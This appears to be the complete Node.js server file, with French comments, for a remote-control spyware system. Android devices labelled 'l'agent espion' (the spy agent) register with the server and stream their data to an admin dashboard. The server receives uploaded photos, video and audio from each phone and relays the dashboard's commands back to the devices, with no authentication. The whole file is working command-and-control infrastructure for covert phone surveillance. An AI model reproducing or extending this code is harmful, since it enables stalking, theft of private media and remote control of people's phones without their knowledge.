import express from 'express';
import http from 'http';
import { WebSocketServer, WebSocket } from 'ws';
import multer from 'multer';
import cors from 'cors';
import path from 'path';
import { fileURLToPath } from 'url';
import fs from 'fs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const app = express();
const server = http.createServer(app);

// ─── Stockage des médias reçus ───────────────────────────────
const MEDIA_DIR = path.join(__dirname, 'media');
if (!fs.existsSync(MEDIA_DIR)) fs.mkdirSync(MEDIA_DIR, { recursive: true });

const upload = multer({
  storage: multer.diskStorage({
    destination: (req, file, cb) => cb(null, MEDIA_DIR),
    filename: (req, file, cb) => {
      const ext = path.extname(file.originalname) || '';
      cb(null, `${Date.now()}-${Math.random().toString(36).slice(2)}${ext}`);
    },
  }),
});

app.use(cors());
app.use(express.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));
app.use('/media', express.static(MEDIA_DIR));

// ─── Registre des appareils connectés ────────────────────────
// deviceKey -> { ws, info, lastSeen }
const devices = new Map();
// ws -> deviceKey  (pour retrouver l'appareil depuis une connexion)
const wsToDevice = new Map();

// ─── Diffuse un message JSON à tous les dashboards (clients) ─
function broadcast(type, payload) {
  const msg = JSON.stringify({ type, payload, ts: Date.now() });
  for (const client of dashboardClients) {
    if (client.readyState === WebSocket.OPEN) client.send(msg);
  }
}

// ─── WebSocket principal (2 types de clients) ────────────────
const wss = new WebSocketServer({ server, path: '/ws' });
const dashboardClients = new Set();

wss.on('connection', (ws, req) => {
  const url = new URL(req.url, `http://${req.headers.host}`);
  const role = url.searchParams.get('role'); // 'device' | 'dashboard'

  if (role === 'device') {
    // ── Connexion de l'app Android (l'agent espion) ──
    ws.on('message', (raw) => {
      let data;
      try { data = JSON.parse(raw); } catch { return; }
      handleDeviceMessage(ws, data);
    });
  } else {
    // ── Connexion du dashboard admin ──
    dashboardClients.add(ws);
    // Envoi immédiat de l'état actuel
    ws.send(JSON.stringify({
      type: 'state',
      payload: { devices: [...devices.values()].map(d => ({ key: d.key, info: d.info, online: true })) },
    }));
    // Commandes envoyées par le dashboard
    ws.on('message', (raw) => {
      try {
        const data = JSON.parse(raw);
        if (data.type === 'command_to_device') {
          sendToDevice(data.deviceKey, data.command, data.args || {});
        }
      } catch {}
    });
    ws.on('close', () => dashboardClients.delete(ws));
  }
});

// ─── Gestion des messages reçus de l'app Android ─────────────
function handleDeviceMessage(ws, data) {
  const { type, payload } = data;

  // Enregistrement initial de l'appareil
  if (type === 'register') {
    const key = payload.deviceId || 'unknown';
    devices.set(key, { key, ws, info: payload, lastSeen: Date.now() });
    wsToDevice.set(ws, key);
    broadcast('device_online', { key, info: payload });
    return;
  }

  const deviceKey = wsToDevice.get(ws);
  const device = devices.get(deviceKey);
  if (device) device.lastSeen = Date.now();

  // Relaye tout vers le dashboard
  broadcast(type, { deviceKey, ...payload });
}

// ─── Commandes envoyées du dashboard vers l'appareil ─────────
function sendToDevice(deviceKey, command, args = {}) {
  const device = devices.get(deviceKey);
  if (device && device.ws.readyState === WebSocket.OPEN) {
    device.ws.send(JSON.stringify({ type: 'command', payload: { command, args } }));
    return true;
  }
  return false;
}

// ─── API REST pour le dashboard ──────────────────────────────
app.get('/api/devices', (req, res) => {
  res.json([...devices.values()].map(d => ({ key: d.key, info: d.info, online: d.ws.readyState === WebSocket.OPEN })));
});

// Réception de photos/vidéos/audio (multipart)
app.post('/api/media/:deviceKey', upload.single('file'), (req, res) => {
  const { deviceKey } = req.params;
  const kind = req.body.kind || 'photo';
  const file = req.file;
  if (!file) return res.status(400).json({ error: 'no file' });
  const url = `/media/${file.filename}`;
  broadcast('media', { deviceKey, kind, url, size: file.size, mimetype: file.mimetype });
  res.json({ ok: true, url });
});

// Commandes HTTP (alternative au WS pour le dashboard)
app.post('/api/command/:deviceKey', (req, res) => {
  const { deviceKey } = req.params;
  const { command, args } = req.body;
  const ok = sendToDevice(deviceKey, command, args);
  res.json({ ok });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, '0.0.0.0', () => {
  console.log(`\n🚀 Serveur de contrôle à distance démarré`);
  console.log(`   Dashboard : http://localhost:${PORT}`);
  console.log(`   WebSocket : ws://localhost:${PORT}/ws\n`);
});